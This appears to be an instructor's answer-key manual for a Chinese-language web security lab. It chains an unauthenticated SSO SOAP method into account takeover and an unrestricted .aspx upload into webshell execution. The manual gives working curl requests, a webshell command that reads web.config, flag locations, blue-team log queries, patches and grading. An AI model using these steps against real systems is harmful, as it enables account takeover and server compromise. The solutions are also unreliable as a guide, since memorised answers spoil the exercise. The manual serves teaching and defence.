# 講師手冊

本手冊含完整解答，請勿發給學員。學員只需要 `docs/student-handout.md`、Lab 網址與學生帳號密碼。

## 教學目標

學員完成本 Lab 後能夠：

1. 從瀏覽器流量看懂一套「入口網站簽發一次性識別碼、子系統反查身分」的 SSO 交接流程。
2. 從 WSDL 與服務說明頁找出 Web Service 的授權缺口：同一個服務裡，只有一個 operation 沒有要求 `AuthHeader`。
3. 理解「簽發端缺認證」加上「消費端盲信映射表」為什麼會組成預認證帳號接管，以及只修其中一端為什麼不夠。
4. 利用公開資訊（人員名錄、帳號命名規則）挑出高價值目標。
5. 把認證繞過串到另一個子系統的上傳漏洞，從「登入後才能用的功能」走到伺服器端程式執行，並說明前置漏洞如何放大後續漏洞的嚴重度。
6. 用良性探針（`<%=7*6%>`）證明伺服器端執行，再以最少操作取得證據（讀設定檔）。
7. 從 SSO 稽核紀錄、Web Service 呼叫紀錄、兩個子系統的登入紀錄與反向代理存取紀錄重建攻擊時間軸。
8. 寫出可重現、證據完整、根因與修補對應清楚的漏洞報告。

## 對應的真實案例

本 Lab 依講師在授權測試中實際發現的漏洞重建，校名、網域、帳號、IP 全部換成虛構資料。保留的技術細節如下：

| 真實環境 | Lab |
|---|---|
| `SSOGUID.asmx` 的 `GetGUIDValue(strUserId)` 匿名可呼叫，任意帳號都能寫入 GUID 對應 | 相同，SOAP 1.1／1.2 皆可 |
| 教務系統 `Login.aspx?GUID=` 只要反查得到帳號就簽發 `.ASPXAUTH` | `/NCLU/Login.aspx?GUID=`，行為相同 |
| 格式錯誤回 `alert('GUID資料型態錯誤!')`，查無回 `alert('Timeout Error!')`，兩者都不設 cookie | 相同 |
| 成功時回 200、設 `ASP.NET_SessionId` 與 30 分鐘的 `.ASPXAUTH`（256 hex）、內嵌 `top.location.href = 'MainFrame.aspx';` | 相同 |
| 教職員帳號為姓氏拼音全拼加名字字首，官網可查到 | 威妥瑪拼音，官網「行政單位」人員表有 Email |
| ASP.NET WebForms、IIS 10、frameset 介面 | 外觀與標頭模仿 WebForms／IIS，實作為 Flask |
| 同一信任模型影響多個子系統 | Lab 實作教務系統與場地借用系統，入口網站上其他系統顯示「維護中」 |
| 場地借用系統 `login.aspx?GUID=` 回 `302 Default.aspx` 並設 `ASP.NET_SessionId` | 相同 |
| M050「場地借用辦法管理」上傳不檢查副檔名，以 `Documents/<隨機>.<原副檔名>` 存在網站目錄下 | 相同，隨機檔名 10 碼 |
| 表單欄位 `ctl00$ContentPlaceHolder1$FileUpload1`、按鈕 `But_Upload`（儲存）、隱藏欄位 `Edit_Status`、`Hid_FN`，成功時 `swal('已存檔完成!!')` | 相同，欄位名稱由 WebForms 的 Master Page 自動產生 |
| `Documents/` 仍由 ASP.NET 處理，`xqzz<%=7*6%>xqzz` 回 `xqzz42xqzz` | 相同，回應長度同樣是 10 bytes |
| 非管理員的教職員就能使用 M 系列管理頁 | 相同，任何教職員都能進 M010、M020、M050 |
| IIS 上的 ASP.NET | 真正的 ASP.NET（Mono 6.12）跑在 Linux 容器；webshell 要呼叫 `/bin/sh` 而不是 `cmd.exe` |

刻意沒有重建的部分：真實案例中拿到伺服器權限後的內網橫向移動。Lab 的場地借用系統容器放在獨立網路，連不到資料庫與其他系統的內部埠。教務系統的 `utility/DownloadFile.aspx` 只提供登入後下載課程大綱，沒有可利用的漏洞。

## 環境部署

### 需求

- Docker Engine 24 以上、Docker Compose v2
- 2 CPU、3 GB 記憶體、約 4 GB 磁碟（場地借用系統的 Mono 映像約 550 MB）
- 主機的 80、443 埠（可在 `.env` 改）

### 啟動

```bash
cp .env.example .env           # 正式部署設定：nclu.yuan-tw.net、Let's Encrypt、對外開放
docker compose up -d --build   # 第一次約 2–3 分鐘
scripts/credentials.sh         # 查看學生帳號、藍隊帳號的密碼與四面旗標
```

`docker compose ps -a` 中 `seed` 顯示 `Exited (0)`、其餘服務 `running` 即完成。

密碼與旗標在第一次啟動時隨機產生，保存在密鑰 volume，重新啟動不會變。要指定固定值（例如每學期沿用同一組），把 `.env.example` 複製成 `.env` 後填入。

### 網域與憑證

| 用法 | DNS | `.env` | 學員端 |
|---|---|---|---|
| 正式網域、正式憑證（`.env.example` 的設定） | `www`、`sso`、`acade`、`ccsys` 的 A 紀錄（或 `*.nclu.yuan-tw.net` 萬用紀錄）指到 Lab 主機 | `LAB_TLS=ssl@ncse.tw`、`LAB_BIND=0.0.0.0` | 直接開網址 |
| 本機或內網（沒有 `.env` 時的預設） | 不設 DNS，學員執行 `sudo scripts/hosts.sh <Lab IP>` | `LAB_TLS=internal`、`LAB_BIND=127.0.0.1` | 改 hosts，從 `http://ca.nclu.yuan-tw.net/root.crt` 下載根憑證匯入瀏覽器與 Burp |

- 正式憑證由 Caddy 自動向 Let's Encrypt 申請。網際網路必須連得到 Lab 主機的 80 與 443 埠，`LAB_HTTPS_PORT`、`LAB_HTTP_PORT` 要維持 443 與 80。
- DNS 在 Cloudflare 時設成 DNS only（灰雲）。開代理會讓 `Server` 標頭變成 cloudflare、藍隊紀錄裡的來源 IP 全變成 Cloudflare 的 IP，WAF 也可能擋下 SOAP 請求。
- 內部憑證模式下，`ca` 子網域只提供公開的根憑證，不含私鑰。講師也可以用 `scripts/export-ca.sh` 匯出檔案再發放。
- 網域可以隨時改：修改 `LAB_DOMAIN` 後 `docker compose up -d`，seed 會同步所有 Email 與文件內的網址。
- Lab 對外開放時，建議用防火牆只開放給上課的來源 IP，課程結束後關閉。

### 教室部署方式

| 方式 | 作法 | 注意 |
|---|---|---|
| 每人一套（建議） | 學員在自己電腦執行上面的指令 | 互不干擾，可以放心改成績 |
| 全班共用一套 | 講師主機用正式網域與正式憑證，或學員執行 `sudo scripts/hosts.sh <講師主機 IP>` | 成績、Session、紀錄是共用的，學員彼此看得到對方的操作結果；上傳到場地借用系統的 webshell 會出現在「借用辦法」清單，其他學員可以直接使用。課前與課後執行 `scripts/reset.sh` |

共用時已有的保護：`b11305018`、`b11305027`、`hsiehml` 不會因密碼錯誤被鎖定，也不能自行改密碼；`lab.*` 系統參數無法修改；目標帳號的教務權限被移除時，`docker compose up -d` 會補回。

### 攻擊端工作站

```bash
docker compose --profile tools run --rm toolbox
```

工作站在 `edge` 網路上，只能經過反向代理連到四個網站，連不到資料庫與服務容器。工作目錄 `/workspace` 對應 repo 的 `workspace/`。

### 重置

```bash
scripts/reset.sh
```

會刪除所有資料（成績異動、場地借用系統的上傳檔案與資料庫、紀錄、密鑰、CA），重新產生一模一樣的學校資料。CA 也會重新產生，學員要重新匯入憑證。

## 系統與帳號

| 主機 | 用途 | 技術外觀 |
|---|---|---|
| `www.nclu.yuan-tw.net` | 學校官網、行政單位人員名錄、計網中心文件 | Apache |
| `sso.nclu.yuan-tw.net` | 校務單一入口、`/SSOWS/SSOGUID.asmx`、SSO 管理後台 `/Admin/` | IIS 10、ASP.NET 4 |
| `acade.nclu.yuan-tw.net` | 教務系統 `/NCLU/` | IIS 10、ASP.NET WebForms |
| `ccsys.nclu.yuan-tw.net` | 總務處場地借用管理系統 `/GA/Space/` | IIS 10、ASP.NET WebForms（實際為 Mono） |

| 帳號 | 身分 | 教務系統角色 | 用途 |
|---|---|---|---|
| `b11305018` | 資工三學生 洪建中 | 學生 | 發給學員 |
| `b11305027` | 資工三學生 | 學生 | 第二個學生帳號，測試學生之間的授權 |
| `hsiehml` | 計網中心資訊安全組 謝明倫 | 一般教職員 | 藍隊；SSO 管理後台 |
| `linyt` | 註冊組 林雅婷 | 註冊組（成績） | 目標 |
| `wangsf` | 註冊組組長 王淑芬 | 註冊組（成績） | 目標 |
| `chenyh` | 計網中心系統發展組 陳彥宏 | 系統管理 | 目標 |
| `huangcm`、`wups` | 課務組 | 課務組 | 次要目標 |
| `chiangkh`、`yangsh` 等 | 總務處事務組（場地借用業務） | 一般教職員 | 可取得 STAFF 公告旗標；場地借用系統的合法管理者 |
| 各系教師 | 教師 | 教師（成績登錄） | 可竄改自己授課的成績 |

`b11305018`、`b11305027`、`hsiehml` 的密碼用 `scripts/credentials.sh` 查看，其他帳號的密碼在 seed 時隨機產生，不會輸出。

場地借用系統沒有角色表：學生只能查詢與申請；任何教職員（faculty、staff）都能進 M 系列管理頁，這是第二條鏈要利用的授權問題。

## 解題流程

### 1. 偵察官網

- `https://www.nclu.yuan-tw.net/units/` → 行政單位 → 教務處註冊組：林雅婷的業務職掌是「學生成績登錄與管理、成績更正」，Email `linyt@nclu.yuan-tw.net`。
- 計算機與網路中心系統發展組：陳彥宏負責「教務系統帳號權限管理、校園單一登入（SSO）子系統介接」，Email `chenyh@nclu.yuan-tw.net`。
- 計網中心的文件 `https://www.nclu.yuan-tw.net/docs/sso-integration` 是給委外廠商的介接說明，寫出了 `SSOGUID.asmx` 的位址、四個方法、GUID 流程與帳號格式。
- `https://www.nclu.yuan-tw.net/docs/account`：Email 前綴就是全校統一帳號。

### 2. 觀察合法流程

用 `b11305018` 登入 `https://sso.nclu.yuan-tw.net/Portal/Login.aspx`，點「教務系統」，在 Burp 會看到：

```
GET /Portal/Launch.aspx?sys=ACADE        → 302 Location: https://acade.nclu.yuan-tw.net:443/NCLU/Login.aspx?GUID=3f0c…
GET /NCLU/Login.aspx?GUID=3f0c…          → 200 Set-Cookie: .ASPXAUTH=…；body: top.location.href = 'MainFrame.aspx'
```

學員要注意兩件事：GUID 是瀏覽器帶過去的，教務系統只拿到一個 GUID；GUID 是入口網站在伺服器端產生的，瀏覽器看不到產生的過程。

### 3. 找到 Web Service

三條路都通：

- 官網的介接文件直接寫了位址。
- `https://sso.nclu.yuan-tw.net/robots.txt` 有 `Disallow: /SSOWS/`。
- 目錄掃描找到 `/SSOWS/`（回 403），再試 `.asmx` 常見命名。

### 4. 讀 WSDL

`https://sso.nclu.yuan-tw.net/SSOWS/SSOGUID.asmx?WSDL` 的 `SSOGUIDSoap` binding 中，`AuthenticateUser`、`GetUserIdByGUID`、`GetUserProfile` 都宣告了：

```xml
<soap:header message="tns:GetUserIdByGUIDAuthHeader" part="AuthHeader" use="literal" />
```

只有 `GetGUIDValue` 與 `HelloWorld` 沒有。服務說明頁 `?op=GetGUIDValue` 也可以看到範例請求沒有 `soap:Header`。

### 5. 匿名鑄造 GUID

```bash
curl -s https://sso.nclu.yuan-tw.net/SSOWS/SSOGUID.asmx \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/GetGUIDValue"' \
  --data-binary '<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><GetGUIDValue xmlns="http://tempuri.org/"><strUserId>linyt</strUserId></GetGUIDValue></soap:Body>
</soap:Envelope>'
```

回應：

```xml
<GetGUIDValueResponse xmlns="http://tempuri.org/"><GetGUIDValueResult>5698efb0-9437-43bc-8434-e27640403df6</GetGUIDValueResult></GetGUIDValueResponse>
```

`GetUserIdByGUID` 需要 `AuthHeader`，學員如果試著匿名呼叫會拿到 `Unauthorized client.`，這是正常的，可以用來討論「同一個服務授權不一致」。

### 6. 帶 GUID 進入教務系統

```bash
curl -s -D - -c cookies.txt "https://acade.nclu.yuan-tw.net/NCLU/Login.aspx?GUID=5698efb0-9437-43bc-8434-e27640403df6"
```

回 200，設定 `.ASPXAUTH`，body 含 `top.location.href = 'MainFrame.aspx';`。瀏覽器做法：直接把網址貼到網址列即可登入。

GUID 預設 120 秒有效（`GUID_TTL_SECONDS`），可以重複使用。

### 7. 旗標

| 旗標 | 位置 | 需要的身分 |
|---|---|---|
| `FLAG_STAFF_ANN` | 公告事項 → 置頂的「教務系統帳號權限年度清查」 | 任一教職員（學生看不到） |
| `FLAG_REG` | 成績更正紀錄，第 7 筆的備註 | 註冊組（`linyt`、`wangsf`） |
| `FLAG_SYS` | 系統參數 → `lab.flag` | 系統管理（`chenyh`） |
| `FLAG_RCE` | 場地借用系統伺服器 `/srv/www/GA/Space/web.config` 的 `appSettings` → `SystemTag` | 場地借用系統伺服器的程式執行權限 |

旗標值用 `scripts/credentials.sh` 查看。

### 8. 進階觀察

- 帳號枚舉：對不存在的帳號鑄造 GUID 後登入，會得到 `alert('查無使用者資料!')`，與存在的帳號回應不同。
- 隨機猜 GUID 不可行：合法格式的隨機值一律回 `Timeout Error!`，GUID 空間是 122 bit。
- 影響展示：以 `linyt` 身分在「成績維護」修改任一學生成績，系統會以 `linyt` 的名義寫入成績更正紀錄。這是報告中「最壞後果」的證據，也說明稽核紀錄裡的操作者可能不是本人。

### 9. 第二條鏈：場地借用系統上傳

學員從入口網站的「場地借用系統」磚，或官網總務處事務組的公告「場地借用改採線上申請」，會找到 `https://ccsys.nclu.yuan-tw.net/GA/Space/`。這個系統和教務系統用同一個 GUID 交接，所以第 5 步鑄造的 GUID 可以直接拿來登入：

```bash
curl -s -D - -o /dev/null -c space.txt "https://ccsys.nclu.yuan-tw.net/GA/Space/login.aspx?GUID=<GUID>"
# HTTP/1.1 302 Found
# Location: /GA/Space/Default.aspx
# Set-Cookie: ASP.NET_SessionId=…; path=/GA/Space
```

以學生身分登入只看得到查詢與申請；用任一教職員帳號（例如總務處事務組的 `yangsh`，或計網中心的 `hsiehml`）登入，左側選單多出 M010、M020、M050 三個管理頁。M050「場地借用辦法管理」可以上傳文件，清單裡每個檔案的連結是 `Documents/<10 碼隨機>.<原副檔名>`。

1. 上傳一個 PDF，觀察存檔名稱保留了 `.pdf`。
2. 上傳內容為 `xqzz<%=7*6%>xqzz` 的 `probe.aspx`，回應出現 `swal('已存檔完成!!')`，清單多一筆 `Documents/xxxxxxxxxx.aspx`。
3. GET 該檔：靜態伺服會原樣回傳 `<%=7*6%>`，實際回傳 `xqzz42xqzz`（10 bytes），代表伺服器端執行。
4. 換成 webshell（範例見 `solutions/exploit.py` 的 `WEBSHELL`），以 `/bin/sh -c` 執行指令，讀取 `web.config`：

```bash
curl -s "https://ccsys.nclu.yuan-tw.net/GA/Space/Documents/<shell>.aspx?c=id;hostname;grep%20-E%20'SystemTag|SsoClient'%20web.config"
# uid=10002(iis) gid=999(iis) groups=999(iis)
# ga-web01
#     <add key="SsoClientSecret" value="…" />
#     <add key="SystemTag" value="NCLU{…}" />
```

`web.config` 裡除了旗標，還有場地借用系統呼叫 SSO 用的 `SsoClientSecret`。這是報告裡「讀取 web.config 取得連線字串、橫向移動」的教學點：拿到伺服器權限的攻擊者可以冒用這個子系統去呼叫 SSO 的 `GetUserProfile` 等方法。Lab 的場地借用系統放在獨立的 `ga` 網路，只連得到 SSO 的 Web Service，連不到資料庫與其他系統的內部埠，經過反向代理連其他網站也會被拒絕，所以橫向移動到此為止。

學員常見的卡關點：

- 網路上的 ASP.NET webshell 多半呼叫 `cmd.exe`。Lab 的 ASP.NET 實際跑在 Linux 的 Mono 上，要改成 `/bin/sh`。`uname -a` 會看到 Linux，報告中可以照實寫。
- 每個新的 `.aspx` 第一次請求要先編譯，約需 1–3 秒。
- 上傳表單是 multipart，隱藏欄位（`__VIEWSTATE`、`__EVENTVALIDATION`、`Edit_Status`、`Hid_FN`）要全部帶上，少了會被 WebForms 拒絕。

### 解題腳本

逐步的指令與實際輸出見 [`poc-walkthrough.md`](poc-walkthrough.md)（Mac 終端機版本，適合課堂示範）。

```bash
solutions/run.sh                    # 兩條鏈都跑，目標自動挑選
solutions/run.sh --user wangsf      # 第一條鏈指定帳號
solutions/run.sh --rce-user yangsh  # 第二條鏈指定帳號
solutions/run.sh --skip-rce         # 只跑第一條鏈
```

`exploit.py` 會從官網名錄挑出業務職掌含「成績」「教務系統」「權限」的帳號、逐一鑄造 GUID、登入教務系統，再只用 GET 走過選單收集旗標；接著用同一個漏洞登入場地借用系統，上傳探針與 webshell，讀出 `web.config`。`exploit.sh` 與 `exploit_rce.sh` 分別是兩條鏈的最小 PoC，步驟與原始報告相同。`solutions/run.sh` 以唯讀方式把 `solutions/` 掛進工作站，不會在學員看得到的 `workspace/` 留下檔案。

## 提示卡

依進度分階段發放。

| 階段 | 提示 |
|---|---|
| 1 | 用你的學生帳號從校務單一入口點進教務系統，把每一個請求都記下來。教務系統怎麼知道你是誰？ |
| 2 | 學校給委外廠商看的介接文件常常放在官網上。也看看 SSO 主機的 `robots.txt`。 |
| 3 | 打開 WSDL，比較每個 operation 的 binding。哪一個跟其他的不一樣？ |
| 4 | 你要的是有權限的教職員帳號。官網的「行政單位」寫了每個人負責什麼。 |
| 5 | 入口網站上還有其他子系統。它們登入的方式跟教務系統一樣嗎？ |
| 6 | 管理頁的上傳功能會把檔案存在哪裡？存下來的檔名保留了什麼？ |

## 藍隊演練

### 情境

註冊組反映：某學生的成績在系統上被修改，但成績更正紀錄上的承辦人林雅婷表示她沒有做過。資訊安全組（`hsiehml`）要調查發生了什麼事，並確認其他子系統有沒有受到影響。

講師（或紅隊學員）先執行一次攻擊：以 `linyt` 身分修改一筆成績，再以任一教職員身分在場地借用系統上傳 webshell。之後讓藍隊學員開始調查。

### 資料來源

| 來源 | 位置 | 可以看到 |
|---|---|---|
| SSO 管理後台總覽 | `https://sso.nclu.yuan-tw.net/Admin/Default.aspx`（`hsiehml` 登入） | 最近由 Web Service 簽發的 GUID |
| GUID 簽發紀錄 | `/Admin/GuidLog.aspx?issuer=WS` | 簽發方式（PORTAL／WS）、來源 IP、校內外分類、帳號、是否已使用 |
| Web Service 呼叫紀錄 | `/Admin/WsLog.aspx` | 每次 SOAP 呼叫的 operation、ClientId（匿名為空）、參數、User-Agent |
| Portal 登入紀錄 | `/Admin/LoginLog.aspx` | `linyt` 當天有沒有登入入口網站 |
| 教務系統登入紀錄 | 教務系統 → 系統管理 → 登入紀錄（需 `chenyh`，可由講師提供截圖或 SQL 結果） | 以 GUID 登入的時間、GUID 前 8 碼、來源 IP |
| 反向代理存取紀錄 | `docker compose logs proxy`（JSON） | 完整的請求時間、路徑、來源 IP、User-Agent；`POST /GA/Space/M050.aspx` 之後緊接 `GET /GA/Space/Documents/*.aspx` |
| 場地借用系統 | 「借用辦法與表單下載」清單、`Documents/` 目錄、`login_log` 資料表（講師以 SQL 提供） | 副檔名為 `.aspx` 的「文件」、上傳者與時間 |

### 參考答案

兩個後台都只顯示 GUID 前 8 碼，避免管理畫面變成可以重放的登入憑證來源；比對時用前 8 碼即可。

正常的 GUID 全部是 `issuer=PORTAL`，而且同一個帳號在 Portal 登入紀錄裡先有一筆成功登入。攻擊留下的特徵：

1. `sso_guid` 出現 `issuer=WS`、來源 IP 分類為「校外」、帳號是 `linyt`。
2. 同一時間 `ws_audit` 有一筆 `GetGUIDValue`，`client_id` 為空，User-Agent 是 `curl/…` 或 `python-requests/…`。
3. 數秒到數十秒後，教務系統 `login_log` 有一筆 `method=GUID`、帳號 `linyt`、GUID 前 8 碼與第 1 點相同，來源 IP 與第 1 點相同。
4. Portal 登入紀錄裡，`linyt` 在這段時間沒有任何登入。
5. 之後 `grade_corrections` 出現 `operator=linyt` 的紀錄。

講師可以直接用 SQL 驗證：

```bash
docker compose exec db psql -U postgres -d idm -c \
  "select created_at, guid, user_id, issuer, client_ip, user_agent, consumed_at from sso_guid where issuer='WS' order by created_at"
docker compose exec db psql -U postgres -d idm -c \
  "select ts, client_ip, operation, client_id, params, result from ws_audit where operation='GetGUIDValue' order by ts"
docker compose exec db psql -U postgres -d acade -c \
  "select ts, user_id, method, guid, client_ip, success, reason from login_log where ts > now() - interval '1 day' order by ts"
docker compose exec space sqlite3 -header /srv/data/space.db \
  "select uploaded_at, uploaded_by, orig_name, file_name from documents order by uploaded_at"
docker compose exec space sqlite3 -header /srv/data/space.db \
  "select ts, user_id, substr(guid,1,8) guid8, client_ip, success, reason from login_log order by ts"
docker compose exec space ls -la /srv/www/GA/Space/Documents
```

場地借用系統的特徵：`documents` 出現原檔名為 `*.aspx` 的紀錄，上傳者是剛透過 WS 簽發 GUID 登入的帳號；反向代理紀錄裡，同一個來源 IP 在上傳後立刻請求 `Documents/*.aspx`，回應長度很小（探針是 10 bytes）。

### 預期的處置建議

- 立即：在反向代理阻擋外部對 `/SSOWS/` 的存取（在 SSO 停用 `linyt` 帳號擋不住：漏洞模式下教務系統不檢查 SSO 帳號狀態，GetGUIDValue 也照樣簽發）；撤銷 `linyt`、`chenyh` 等受影響帳號在教務系統的所有 Session（系統管理 → Session 管理）；還原被竄改的成績。
- 立即（場地借用系統）：保留證據後移除 `Documents/` 中所有可執行副檔名的檔案；輪替 `web.config` 中外洩的 SSO 介接密鑰（`SsoClientSecret`）；檢查伺服器上是否有其他被植入的檔案。
- 短期：輪替教務系統的票據金鑰，讓所有既有的 `.ASPXAUTH` 失效；回溯所有 `issuer=WS` 的 GUID 與對應的登入。
- 長期：見下一節的修補模式。

## 修補模式

```bash
LAB_MODE=patched docker compose up -d
```

（或在 `.env` 設 `LAB_MODE=patched`。）修補模式一次套用兩端的修補：

| 位置 | 修補內容 |
|---|---|
| `GetGUIDValue` | 必須帶 `AuthHeader`，ClientId 要有 `GetGUIDValue` 權限（只有 `PORTAL`），來源 IP 要在該 Client 允許的網段（校內伺服器網段）；帳號必須存在且未停用 |
| `GetUserIdByGUID` | 只接受入口網站簽發（`issuer=PORTAL`）、對象相符（`audience=ACADE`）、30 秒內、未使用過的 GUID；查詢成功時以單一 SQL 原子標記為已使用 |
| 教務系統 | 反查時帶 `strAudience=ACADE` |
| 場地借用系統登入 | 反查時帶 `strAudience=SPACE` |
| 場地借用系統 M 系列 | 只有總務處事務組（`GA-GEN`）的人能進管理頁 |
| 場地借用系統 M050 上傳 | 副檔名白名單（pdf、doc、docx、odt、xls、xlsx、jpg、jpeg、png）＋檔頭比對＋存檔副檔名由伺服器決定＋10 MB 上限 |
| 場地借用系統 `Documents/` | 放一個 `web.config` 清除 handler 對應，目錄內所有檔案一律當靜態檔，漏洞模式時已上傳的 `.aspx` 也不再執行 |

驗證：

```bash
solutions/run.sh --user linyt
# [2] 匿名呼叫 GetGUIDValue(strUserId=linyt)
#     鑄造失敗：HTTP 500，Unauthorized client.
tests/run.sh patched   # 28/28 通過
```

合法流程仍然正常；同一個 GUID 第二次使用會得到 `Timeout Error!`。場地借用系統的修補分成三層，任何一層都能擋下這次 RCE：授權（M 系列限事務組）、上傳檢查（白名單與檔頭）、執行環境（上傳目錄不執行）。講解時可以讓學員討論只修其中一層時，攻擊者還有哪些路可走。

講解重點：兩端各自修補都能擋下這次攻擊，但只修簽發端的話，任何拿到 `PORTAL` 憑證或能從校內網段呼叫的人仍然可以替任何人簽發 GUID；只修消費端的話，攻擊者鑄造的 GUID 因 `issuer=WS` 被拒，但其他沒有修的子系統仍然中招。原始案例有六個子系統共用同一個信任模型，所以修補要從 SSO 端開始，再逐一更新子系統。

更好的長期作法是改用有簽章的標準協定（SAML 2.0 或 OpenID Connect），讓子系統驗證身分提供者的簽章，而不是查一張任何人都寫得進去的對應表。

## 討論題

1. 介接文件寫 `GetGUIDValue`「入口網站使用」。開發者為什麼會覺得不需要驗證呼叫端？「只有我們自己的程式會呼叫」這個假設在哪裡失效？
2. WSDL 與 `?op=` 說明頁該不該對外開放？關掉它們算不算修補？
3. 教務系統的錯誤訊息洩漏了什麼？`查無使用者資料!` 和 `Timeout Error!` 應該合併嗎？
4. 人員名錄公開 Email 是學校的正常需求。在這個案例裡，帳號可預測要負多少責任？
5. 攻擊者用 `linyt` 身分改成績後，成績更正紀錄上的承辦人是 `linyt`。這對事後究責有什麼影響？系統應該多記錄什麼？
6. 如果 GUID 改成一次性、10 秒有效，攻擊還成立嗎？為什麼這不是根本解？
7. 藍隊在 SSO 停用 `linyt` 帳號後，攻擊者仍然能以 `linyt` 身分進入教務系統。子系統應該在什麼時間點向身分提供者確認帳號狀態？
8. 場地借用系統的上傳檔名有隨機化，為什麼還是被打穿？只改成「隨機檔名＋固定副檔名」夠不夠？
9. 原始報告把這個上傳漏洞評為 Critical，理由之一是「前置鏈讓匿名者也能到達」。只看上傳漏洞本身（需要教職員登入），你會評幾級？前置漏洞修好之後，這個上傳漏洞還需要修嗎？

## 評分建議

| 項目 | 配分 | 標準 |
|---|---|---|
| 取得 `FLAG_STAFF_ANN` | 10 | — |
| 取得 `FLAG_REG` | 10 | — |
| 取得 `FLAG_SYS` | 10 | — |
| 取得 `FLAG_RCE` | 15 | 用良性探針先證明執行，再取得旗標 |
| 重現步驟 | 20 | 第三者照著做可以成功；含完整請求與回應 |
| 根因分析 | 15 | 分別指出簽發端缺認證、消費端盲信、帳號可預測、上傳不檢查、上傳目錄可執行、管理頁授權過寬，並說明如何串起來 |
| 修補建議 | 15 | 每個根因有對應修補；含緊急應變（阻擋、撤銷 Session、輪替金鑰、移除植入檔案、回溯紀錄） |
| 測試規範 | 5 | 沒有暴力破解、沒有破壞資料、改過的成績有還原、上傳的測試檔有列出 |

## 疑難排解

| 狀況 | 處理 |
|---|---|
| 瀏覽器出現憑證警告 | 內部憑證模式：匯入 `http://ca.nclu.yuan-tw.net/root.crt`，`scripts/reset.sh` 後 CA 會重新產生，要重新匯入。正式憑證模式：`docker compose logs proxy` 查看 Let's Encrypt 申請是否失敗（常見原因是 80 埠連不到或 DNS 還沒生效） |
| 80 或 443 被占用 | `.env` 改 `LAB_HTTPS_PORT=8443`、`LAB_HTTP_PORT=8080`，網址要帶埠號 |
| `seed` 顯示 `半初始化狀態` | `docker compose down -v` 後重新 `up` |
| 帳號被鎖 | 以 `hsiehml` 登入 SSO 管理後台 → 帳號 → 解除鎖定。發給學員與藍隊的三個帳號不會被鎖 |
| 忘記密碼或旗標 | `scripts/credentials.sh` |
| 確認環境正常 | `tests/run.sh vulnerable` 應顯示 33/33 通過 |
| 教務系統一直跳 `Timeout Error!` | GUID 已過期（預設 120 秒），重新鑄造 |
| 場地借用系統上傳後 GET `.aspx` 很慢 | 第一次請求要編譯，約 1–3 秒；第一次啟動容器後的第一個請求可能更久 |
| 學員的 webshell 沒有輸出 | 確認呼叫的是 `/bin/sh` 而不是 `cmd.exe`，並把 stderr 一起導到輸出（`2>&1`） |
| 想清掉場地借用系統的上傳檔案但保留其他資料 | `docker compose rm -sf space && docker volume rm nclu-lab_space_docs nclu-lab_space_data && docker compose up -d` |
| 學員之間互相干擾 | 改成每人一套，或課後 `scripts/reset.sh` |
